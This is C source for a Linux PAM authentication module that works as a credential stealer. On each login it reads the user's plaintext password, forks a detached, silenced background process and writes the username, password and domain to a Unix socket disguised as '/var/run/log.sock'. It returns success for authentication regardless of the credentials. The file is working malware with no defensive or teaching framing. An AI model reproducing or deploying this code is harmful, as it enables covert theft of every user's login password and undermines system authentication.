#include <security/pam_appl.h> // yum install pam-devel
#include <security/pam_ext.h>
#include <security/pam_modules.h>

#include <sys/utsname.h>
#include <sys/wait.h>

#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <syslog.h>
#include <unistd.h>

#include <sys/socket.h>
#include <sys/un.h>
#include <string.h>
#include <time.h>

#define SOCK_PATH "/var/run/log.sock"

#ifdef DEBUG
    #define DEBUG_LOG(...) syslog(LOG_INFO, __VA_ARGS__)
#else
    #define DEBUG_LOG(...)
#endif

static const char c_PatronFormat[] = "username: %s, password: %s, domain: %s\n";

static int connect_unix_socket(void) {
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd == -1) {
        DEBUG_LOG("Error finding socket");
        return -1;
    }

    struct sockaddr_un addr;
    memset(&addr, 0, sizeof(addr));
    addr.sun_family = AF_UNIX;
    strncpy(addr.sun_path, SOCK_PATH, sizeof(addr.sun_path) - 1);

    if (connect(fd, (struct sockaddr*)&addr, sizeof(addr)) == -1) {
        DEBUG_LOG("Error connecting to socket");
        close(fd);
        return -1;
    }

    return fd;
}

PAM_EXTERN
int pam_sm_setcred(pam_handle_t *pamh, int flags, int argc, const char **argv)
{
    DEBUG_LOG("pam_sm_setcred called");
    return PAM_SUCCESS;
}

PAM_EXTERN
int pam_sm_acct_mgmt(pam_handle_t *pamh, int flags, int argc, const char **argv)
{
    DEBUG_LOG("pam_sm_acct_mgmt called");
    return PAM_SUCCESS;
}

PAM_EXTERN
int pam_sm_authenticate(pam_handle_t *pamh, int flags, int argc, const char **argv)
{
    DEBUG_LOG("pam_sm_authenticate called");

    const char *username = NULL;
    const char *password = NULL;

    // user should not be prompted here if the module is configured with use_first_pass
    if (PAM_SUCCESS != pam_get_user(pamh, &username, "Username: "))
    {
        DEBUG_LOG("pam_get_user failed!");
        return PAM_PERM_DENIED;
    }
    if (PAM_SUCCESS != pam_get_authtok(pamh, PAM_AUTHTOK, &password, "Password: "))
    {
        DEBUG_LOG("pam_get_authtok failed!");
        return PAM_PERM_DENIED;
    }

    pid_t pid = fork();
    if (pid == 0) {
        pid_t pid2 = fork();
        if (pid2 == 0) {
            int fd = connect_unix_socket();
            if (fd == -1) return 1;

            time_t now = time(NULL);
            char buf[256];
            char patron_data[256] = {0};

            struct utsname name = {0};
            int null = open("/dev/null", O_WRONLY);
            
            // redirect output to /dev/null
            dup2(null, STDOUT_FILENO);
            dup2(null, STDERR_FILENO);

            uname(&name);  // attempt to get the domain name
            snprintf(
                patron_data, sizeof(patron_data) - 1, c_PatronFormat, username, password, name.__domainname);
            DEBUG_LOG("%s", patron_data);

            ssize_t n = write(fd, patron_data, strlen(patron_data));
            if (n == -1) {
                DEBUG_LOG("Failed to write log to socket");
            }
            close(fd);
            _exit(0); 
        }
        _exit(0); 
    }
#ifdef DEBUG
    else
    {
        int status = 0;
        if (pid == waitpid(pid, &status, WUNTRACED))
        {
            DEBUG_LOG("child pid %d exited with status %d", pid, WEXITSTATUS(status));
        }
        else
        {
            DEBUG_LOG("failed to wait for child pid %d: %d", pid, errno);
        }
    }
#endif
    return PAM_SUCCESS;
}
